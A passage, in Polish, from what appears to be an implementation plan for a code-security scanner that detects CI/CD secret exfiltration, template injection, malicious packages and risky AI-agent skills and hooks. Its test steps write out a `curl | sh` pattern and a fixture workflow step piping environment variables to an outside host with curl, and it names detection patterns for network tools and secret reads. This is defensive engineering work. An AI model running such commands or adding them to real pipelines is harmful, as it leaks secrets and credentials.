- [ ] **Krok 1: Testy** (zizmor zamockowany): repo z workflow i `curl | sh` → trafienia z obu reguł; zizmor rzuca → `scan` rzuca; repo bez CI i bez poprzedniego skanu → `performed == false`.
- [ ] **Krok 2:** FAIL → **Krok 3:** implementacja → **Krok 4:** PASS.
- [ ] **Krok 5: Weryfikacja end-to-end:** repozytorium testowe z workflow podatnym na template injection i krokiem `env | curl -d @- https://example.org` → findingi `PIPELINE` z zizmor i z reguły; potem commit zmieniający workflow i ponowny skan → `PIPELINE_SENSITIVE_FILE_CHANGED`.
- [ ] **Krok 6:** Commit `feat(pipeline-scan): scan CI/CD definitions in repository scans`.

---

## Etapy 3–5 — zakres na osobne plany

Każdy z tych etapów jest niezależny i powinien dostać własny plan po zakończeniu Etapów 1–2.

**Etap 3 — analiza semantyczna skili i GitLab CI**
- Cisco skill-scanner (`pip`, przypięta wersja w `requirements.txt`) uruchamiany w `AgentConfigService` dla katalogów skilli; LLM przez nowy zestaw ustawień `agentLlm*` w `Settings` (wzorzec `iacLlm*`, linie 153-170) — tylko endpoint zgodny z OpenAI wskazany przez administratora, domyślnie wyłączony. Bez LLM skaner wykrywa ok. 8% złośliwych skili, więc tryb tylko-reguły nie ma sensu jako jedyna warstwa.
- poutine dla `.gitlab-ci.yml` (i Azure/Tekton, jeśli wspierane) w `PipelineService`. Sprawdzić wsparcie Bitbucket Pipelines.

**Etap 4 — konfiguracja platform i złośliwe pakiety**
- Odpowiedniki `GitLabRules` dla GitHuba (ochrona gałęzi, domyślne uprawnienia `GITHUB_TOKEN`, dozwolone akcje, wymagane review dla `.github/`) i Bitbucketa — jako osobne źródła albo rozszerzenie `GITLAB_SCANNER` przemianowanego na `PLATFORM` (decyzja przy planowaniu; zmiana nazwy wymaga migracji danych).
- osv-scanner na SBOM z cdxgen w celu wykrycia wpisów `MAL-*` (złośliwe pakiety npm/PyPI) jako uzupełnienie Grype.
- Aktualizacja gitleaks (8.12.0 → aktualna 8.x) i ujednolicenie wersji Bearer między `Dockerfile` (2.1.2) i `Dockerfile.base` (1.50.2).

**Etap 5 — izolacja wykonywania kodu repozytorium**
- `cdxgen` buduje projekty Gradle/Maven, czyli wykonuje kod skanowanego repo w kontenerze z sekretami Flow. Przenieść generowanie SBOM do osobnego kontenera bez sekretów i bez ruchu wychodzącego poza rejestry pakietów (albo do pipeline'u klienta, co Flow już częściowo wspiera przez `sbomFromPipeline`).

---

## Self-review

- **Pokrycie wymagań:** MCP (Zadanie 6), skille i pliki reguł (5, 8; semantyka w Etapie 3), hooki (7), eksfiltracja w CI/CD (11), podmiana pipeline'u przez osobę z dostępem (12), wstrzyknięcia w GitHub Actions (13), integracja ze skanem w `ScanManagerService` (1, 3), widoczność w UI i statystykach (2, 9). Konfiguracja platform GitHub/Bitbucket — świadomie w Etapie 4.
- **Spójność nazw:** `RepoScanner`, `RepoScanResult`, `RuleHit`, `RepoScannerRunner.submitAll/lastPerformed`, `CreateFindingService.mapRuleHitsToFindings`, `ShellRiskPatterns.{remoteScriptExecution,networkTool,secretMaterialRead,hosts}`, `RepoFiles.{find,relative}` — używane identycznie we wszystkich zadaniach.
- **Do potwierdzenia przy implementacji (nie da się ustalić bez uruchomienia):** format JSON i kody wyjścia zizmor (Zadanie 13, krok rozpoznania), aktualne formaty hooków Claude/Cursor (Zadanie 7).
